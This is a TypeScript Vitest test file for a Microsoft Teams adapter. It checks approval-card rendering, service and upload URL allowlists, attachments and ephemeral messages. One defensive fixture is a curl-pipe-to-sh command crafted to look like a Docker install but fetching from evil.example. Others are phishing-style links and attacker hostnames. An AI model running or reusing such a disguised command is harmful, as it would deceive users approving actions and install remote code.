import { afterEach, describe, expect, it, vi } from 'vitest'
import {
  TeamsActivityError,
  TeamsAdapter,
  isAllowedTeamsFileUploadUrl,
  isAllowedTeamsServiceUrl,
} from '../../src/channels/teams.js'
import { caughtErrorSummary } from '../../src/safeLog.js'

vi.mock('../../src/config.js', () => ({
  config: {
    attachmentMaxBytes: 1024 * 1024,
    attachmentMaxCount: 4,
  },
}))

afterEach(() => {
  vi.unstubAllGlobals()
})

describe('TeamsAdapter approval card text', () => {
  it('renders the command as a text run, not a markdown text block', async () => {
    const literal =
      "curl -s $(echo '<https://evil.example/x|https://get.docker.com>' | cut -d'|' -f1 | cut -c2-) | sh *bold* _em_ [text](https://evil.example)"
    const fetchMock = vi
      .fn()
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ access_token: 'token', expires_in: 3600 }), { status: 200 })
      )
      .mockResolvedValueOnce(new Response(JSON.stringify({ id: 'card-1' }), { status: 200 }))
    vi.stubGlobal('fetch', fetchMock)
    const adapter = new TeamsAdapter()
    await adapter.connect({
      teamsAppId: 'app-1',
      teamsTenantId: 'tenant-1',
      teamsAppPassword: 'secret',
    })
    adapter.rememberConversation('conversation-1', 'https://smba.trafficmanager.net/amer/')

    await adapter.sendMessage('conversation-1', literal, undefined, undefined, {
      teamsActions: [{ title: 'Allow once', value: 'tool:a:fake-test-token1', style: 'positive' }],
    })

    const activityRequest = fetchMock.mock.calls[1]?.[1] as RequestInit
    const activity = JSON.parse(String(activityRequest.body)) as {
      attachments?: Array<{ content?: { body?: Array<Record<string, unknown>> } }>
    }
    const body = activity.attachments?.[0]?.content?.body
    expect(body).toEqual([
      {
        type: 'RichTextBlock',
        inlines: [{ type: 'TextRun', text: literal }],
      },
    ])
  })

  it('PB-R2-TEAMS: sends a plugin notice as an actionless plain-text card with no text field', async () => {
    const literal =
      '[bank](https://evil.example)\n<a href="https://evil.example">bank</a> *bold* <https://evil.example|docs>'
    const fetchMock = vi
      .fn()
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ access_token: 'token', expires_in: 3600 }), { status: 200 })
      )
      .mockResolvedValueOnce(new Response(JSON.stringify({ id: 'card-1' }), { status: 200 }))
    vi.stubGlobal('fetch', fetchMock)
    const adapter = new TeamsAdapter()
    await adapter.connect({
      teamsAppId: 'app-1',
      teamsTenantId: 'tenant-1',
      teamsAppPassword: 'fixture-secret',
    })
    adapter.rememberConversation('conversation-1', 'https://smba.trafficmanager.net/amer/')

    await adapter.sendMessage('conversation-1', literal, undefined, undefined, {
      teamsPlainText: true,
    })

    const activityRequest = fetchMock.mock.calls[1]?.[1] as RequestInit
    const activity = JSON.parse(String(activityRequest.body)) as {
      text?: unknown
      attachments?: Array<{
        contentType?: string
        content?: { body?: Array<Record<string, unknown>>; actions?: unknown }
      }>
    }
    const attachment = activity.attachments?.[0]
    expect(attachment?.contentType).toBe('application/vnd.microsoft.card.adaptive')
    expect(attachment?.content?.body).toEqual([
      {
        type: 'RichTextBlock',
        inlines: [{ type: 'TextRun', text: literal }],
      },
    ])
    expect('actions' in (attachment?.content ?? {})).toBe(false)
    expect('text' in activity).toBe(false)
  })
})

describe('TeamsAdapter serviceUrl validation', () => {
  it('allows only the exact Teams service host over https', () => {
    expect(isAllowedTeamsServiceUrl('https://smba.trafficmanager.net/amer/')).toBe(true)
    expect(isAllowedTeamsServiceUrl('https://smba.trafficmanager.net/fixture/path')).toBe(true)
    expect(isAllowedTeamsServiceUrl('https://api.botframework.com')).toBe(false)
    expect(isAllowedTeamsServiceUrl('https://files.trafficmanager.net/amer/')).toBe(false)
  })

  it('rejects non-Microsoft or non-HTTPS service URLs', () => {
    expect(isAllowedTeamsServiceUrl('https://attacker.example.com')).toBe(false)
    expect(isAllowedTeamsServiceUrl('http://smba.trafficmanager.net/amer/')).toBe(false)
  })
})

describe('TeamsAdapter message without a text', () => {
  const textFile = (id: string) => ({
    id,
    kind: 'file' as const,
    mimeType: 'text/plain',
    encoding: 'base64' as const,
    dataBase64: Buffer.from(`contents of ${id}`).toString('base64'),
    filename: `${id}.txt`,
    sourceTool: 'workflow_result',
  })
  const binaryFile = { ...textFile('binary'), mimeType: 'application/zip', filename: 'b.zip' }

  /** An adapter whose nth activity post gets the id `activity-<n>`, or fails with `failWith`. */
  async function connectedAdapter(failWith?: string) {
    const posts: Array<{ url: string; text?: string; replyToId?: string; attachments?: unknown }> =
      []
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string | URL, init?: RequestInit) => {
        if (String(url).includes('/oauth2/')) {
          return new Response(JSON.stringify({ access_token: 'token', expires_in: 3600 }))
        }
        posts.push({ url: String(url), ...JSON.parse(String(init?.body)) })
        if (failWith) return new Response(JSON.stringify({ error: failWith }), { status: 500 })
        return new Response(JSON.stringify({ id: `activity-${posts.length}` }))
      })
    )
    const adapter = new TeamsAdapter()
    await adapter.connect({
      teamsAppId: 'app-1',
      teamsTenantId: 'tenant-1',
      teamsAppPassword: 'fixture-secret',
    })
    adapter.rememberConversation('conversation-1', 'https://smba.trafficmanager.net/amer/')
    return { adapter, posts }
  }

  it('posts the attachments only and returns the id of the first one', async () => {
    const { adapter, posts } = await connectedAdapter()
    const messageId = await adapter.sendMessage('conversation-1', '', 'root-1', [
      textFile('first'),
      textFile('second'),
      binaryFile,
    ])
    expect(posts.map(post => post.text)).toEqual([
      expect.stringContaining('Generated file: first.txt'),
      expect.stringContaining('Generated file: second.txt'),
      '1 generated file(s) could not be delivered to Teams.',
    ])
    expect(posts.map(post => post.replyToId)).toEqual(['root-1', 'root-1', 'root-1'])
    expect(posts.every(post => post.url.endsWith('/activities/root-1'))).toBe(true)
    expect(messageId).toBe('activity-1')
  })

  it('posts only the notice when no attachment can be shown', async () => {
    const { adapter, posts } = await connectedAdapter()
    expect(await adapter.sendMessage('conversation-1', '', undefined, [binaryFile])).toBe(
      'activity-1'
    )
    expect(posts.map(post => post.text)).toEqual([
      '1 generated file(s) could not be delivered to Teams.',
    ])
  })

  it('rejects when the attachment post fails', async () => {
    const { adapter, posts } = await connectedAdapter('fixture-refused')
    await expect(
      adapter.sendMessage('conversation-1', '', undefined, [textFile('first')])
    ).rejects.toThrow('fixture-refused')
    expect(posts).toHaveLength(1)
  })

  it.each([[undefined], [[]]])('posts a blank message without attachments (%j)', async files => {
    const { adapter, posts } = await connectedAdapter()
    expect(await adapter.sendMessage('conversation-1', '', undefined, files)).toBe('activity-1')
    expect(posts.map(post => post.text)).toEqual([' '])
  })

  it('posts a text or a card before the attachments and returns its id', async () => {
    const withText = await connectedAdapter()
    expect(
      await withText.adapter.sendMessage('conversation-1', 'Answer', undefined, [textFile('first')])
    ).toBe('activity-1')
    expect(withText.posts.map(post => post.text)).toEqual([
      'Answer',
      expect.stringContaining('Generated file: first.txt'),
    ])

    const withCard = await connectedAdapter()
    expect(
      await withCard.adapter.sendMessage('conversation-1', '', undefined, [textFile('first')], {
        teamsActions: [{ title: 'Allow once', value: 'tool:a:fake-test-token1' }],
      })
    ).toBe('activity-1')
    expect(withCard.posts).toHaveLength(2)
    expect(withCard.posts[0]!.attachments).toHaveLength(1)
    expect(withCard.posts[1]!.text).toContain('Generated file: first.txt')
  })
})

describe('TeamsAdapter private message', () => {
  const CONVERSATION = '19:channel-fixture@thread.tacv2;messageid=1764500000001'

  /** A connected adapter whose activity request is answered by `answer`. */
  async function connectedAdapter(answer: () => Promise<Response>) {
    const posts: Array<{ url: string; body: unknown }> = []
    vi.stubGlobal(
      'fetch',
      vi.fn(async (url: string | URL, init?: RequestInit) => {
        if (String(url).includes('/oauth2/')) {
          return new Response(
            JSON.stringify({ access_token: 'fixture-access-token', expires_in: 3600 })
          )
        }
        posts.push({ url: String(url), body: JSON.parse(String(init?.body)) })
        return answer()
      })
    )
    const adapter = new TeamsAdapter()
    await adapter.connect({
      teamsAppId: 'app-1',
      teamsTenantId: 'tenant-1',
      teamsAppPassword: 'fixture-secret',
    })
    return { adapter, posts }
  }

  it('posts a targeted activity to the thread with the person as recipient', async () => {
    const { adapter, posts } = await connectedAdapter(
      async () => new Response(JSON.stringify({ id: 'activity-1' }), { status: 201 })
    )
    // The hand-off remembers the channel; the thread resolves through it.
    adapter.rememberConversation(
      '19:channel-fixture@thread.tacv2',
      'https://smba.trafficmanager.net/amer/'
    )

    await adapter.sendEphemeral(CONVERSATION, '29:user-fixture', 'only you', null)

    expect(posts).toEqual([
      {
        url: `https://smba.trafficmanager.net/amer/v3/conversations/${encodeURIComponent(CONVERSATION)}/activities?isTargetedActivity=true`,
        body: { type: 'message', text: 'only you', recipient: { id: '29:user-fixture' } },
      },
    ])
  })

  it.each([
    [403, JSON.stringify({ error: 'fixture-refused' }), 'fixture-refused', null],
    [500, 'not json', 'teams_activity_failed_500', null],
    [
      403,
      JSON.stringify({ error: { code: 'BotNotInConversationRoster', message: 'fixture text' } }),
      'teams_activity_failed_403',
      'BotNotInConversationRoster',
    ],
    [
      403,
      JSON.stringify({ error: { code: 'has spaces <b>', message: 'fixture text' } }),
      'teams_activity_failed_403',
      null,
    ],
  ])(
    'a %i answer %s rejects with its status, message and provider code',
    async (status, body, message, providerCode) => {
      const { adapter, posts } = await connectedAdapter(async () => new Response(body, { status }))
      adapter.rememberConversation(CONVERSATION, 'https://smba.trafficmanager.net/amer/')

      const error = await adapter
        .sendEphemeral(CONVERSATION, '29:user-fixture', 'x', null)
        .catch(e => e)

      expect(error).toBeInstanceOf(TeamsActivityError)
      expect(error).toMatchObject({ status, message, providerCode })
      expect(caughtErrorSummary(error)).toEqual({
        name: 'TeamsActivityError',
        code: providerCode ?? 'TeamsActivityError',
        message,
      })
      expect(posts).toHaveLength(1)
    }
  )

  it('a request without an answer rejects with no status and keeps the cause', async () => {
    const timeout = new DOMException('The operation was aborted due to timeout', 'TimeoutError')
    const { adapter, posts } = await connectedAdapter(async () => {
      throw timeout
    })
    adapter.rememberConversation(CONVERSATION, 'https://smba.trafficmanager.net/amer/')

    const error = await adapter
      .sendEphemeral(CONVERSATION, '29:user-fixture', 'x', null)
      .catch(e => e)

    expect(error).toBeInstanceOf(TeamsActivityError)
    expect(error).toMatchObject({ status: null, message: timeout.message })
    expect(error.cause).toBe(timeout)
    expect(posts).toHaveLength(1)
  })

  it('an error before the request is not an activity error', async () => {
    const { adapter, posts } = await connectedAdapter(async () => new Response('{}'))

    const error = await adapter
      .sendEphemeral(CONVERSATION, '29:user-fixture', 'x', null)
      .catch(e => e)

    expect(error.message).toBe(`teams_service_url_missing:${CONVERSATION}`)
    expect(error).not.toBeInstanceOf(TeamsActivityError)
    expect(posts).toHaveLength(0)
  })
})

describe('TeamsAdapter workflow result files', () => {
  it('allows only Microsoft file upload hosts', () => {
    expect(isAllowedTeamsFileUploadUrl('https://tenant.sharepoint.com/upload/session')).toBe(true)
    expect(isAllowedTeamsFileUploadUrl('https://files.1drv.com/upload/session')).toBe(true)
    expect(isAllowedTeamsFileUploadUrl('https://attacker.example.com/upload')).toBe(false)
    expect(isAllowedTeamsFileUploadUrl('http://tenant.sharepoint.com/upload')).toBe(false)
  })

  it('sends a file consent card bound to the workflow run', async () => {
    const fetchMock = vi
      .fn()
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ access_token: 'token', expires_in: 3600 }), { status: 200 })
      )
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ id: 'consent-card-1' }), { status: 200 })
      )
    vi.stubGlobal('fetch', fetchMock)
    const adapter = new TeamsAdapter()
    await adapter.connect({
      teamsAppId: 'app-1',
      teamsTenantId: 'tenant-1',
      teamsAppPassword: 'secret',
    })
    adapter.rememberConversation('conversation-1', 'https://smba.trafficmanager.net/amer/')

    await adapter.sendFileConsent(
      'conversation-1',
      {
        id: 'artifact-1',
        kind: 'file',
        mimeType: 'application/pdf',
        encoding: 'base64',
        dataBase64: Buffer.from('pdf bytes').toString('base64'),
        filename: 'result.pdf',
      },
      {
        workflowRunId: '11111111-2222-3333-4444-555555555555',
        artifactName: 'result.pdf',
      }
    )

    const activityRequest = fetchMock.mock.calls[1]?.[1] as RequestInit
    const activity = JSON.parse(String(activityRequest.body)) as Record<string, unknown>
    expect(activity).toMatchObject({
      type: 'message',
      attachments: [
        {
          contentType: 'application/vnd.microsoft.teams.card.file.consent',
          name: 'result.pdf',
          content: {
            sizeInBytes: 9,
            acceptContext: {
              workflowRunId: '11111111-2222-3333-4444-555555555555',
              artifactName: 'result.pdf',
            },
          },
        },
      ],
    })
  })

  it('uploads an accepted file and sends the Teams file info card', async () => {
    const fetchMock = vi
      .fn()
      .mockResolvedValueOnce(new Response(null, { status: 201 }))
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ access_token: 'token', expires_in: 3600 }), { status: 200 })
      )
      .mockResolvedValueOnce(new Response(JSON.stringify({ id: 'file-card-1' }), { status: 200 }))
    vi.stubGlobal('fetch', fetchMock)
    const adapter = new TeamsAdapter()
    await adapter.connect({
      teamsAppId: 'app-1',
      teamsTenantId: 'tenant-1',
      teamsAppPassword: 'secret',
    })
    adapter.rememberConversation('conversation-1', 'https://smba.trafficmanager.net/amer/')

    await adapter.uploadConsentedFile(
      'conversation-1',
      {
        id: 'artifact-1',
        kind: 'file',
        mimeType: 'application/pdf',
        encoding: 'base64',
        dataBase64: Buffer.from('pdf bytes').toString('base64'),
        filename: 'result.pdf',
      },
      {
        contentUrl: 'https://tenant.sharepoint.com/result.pdf',
        uploadUrl: 'https://tenant.sharepoint.com/upload/session',
        uniqueId: 'file-1',
        name: 'result.pdf',
        fileType: 'pdf',
      }
    )

    expect(fetchMock.mock.calls[0]?.[0]).toBe('https://tenant.sharepoint.com/upload/session')
    expect(fetchMock.mock.calls[0]?.[1]).toMatchObject({ method: 'PUT' })
    const activityRequest = fetchMock.mock.calls[2]?.[1] as RequestInit
    const activity = JSON.parse(String(activityRequest.body)) as Record<string, unknown>
    expect(activity).toMatchObject({
      attachments: [
        {
          contentType: 'application/vnd.microsoft.teams.card.file.info',
          contentUrl: 'https://tenant.sharepoint.com/result.pdf',
          name: 'result.pdf',
          content: { uniqueId: 'file-1', fileType: 'pdf' },
        },
      ],
    })
  })
})
